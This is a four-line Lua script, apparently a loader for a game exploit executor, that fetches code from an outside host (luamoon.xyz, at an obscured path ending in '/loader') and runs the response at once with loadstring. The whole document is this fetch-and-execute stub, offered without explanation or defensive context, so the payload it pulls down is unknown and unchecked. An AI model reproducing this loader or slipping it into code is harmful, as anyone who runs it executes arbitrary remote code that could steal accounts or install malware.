local res = request({
    Url = "https://luamoon.xyz/nxxmtgghkanuwdovtlkwvlrej/loader",
    Method = "GET"
})
loadstring(res.Body)()
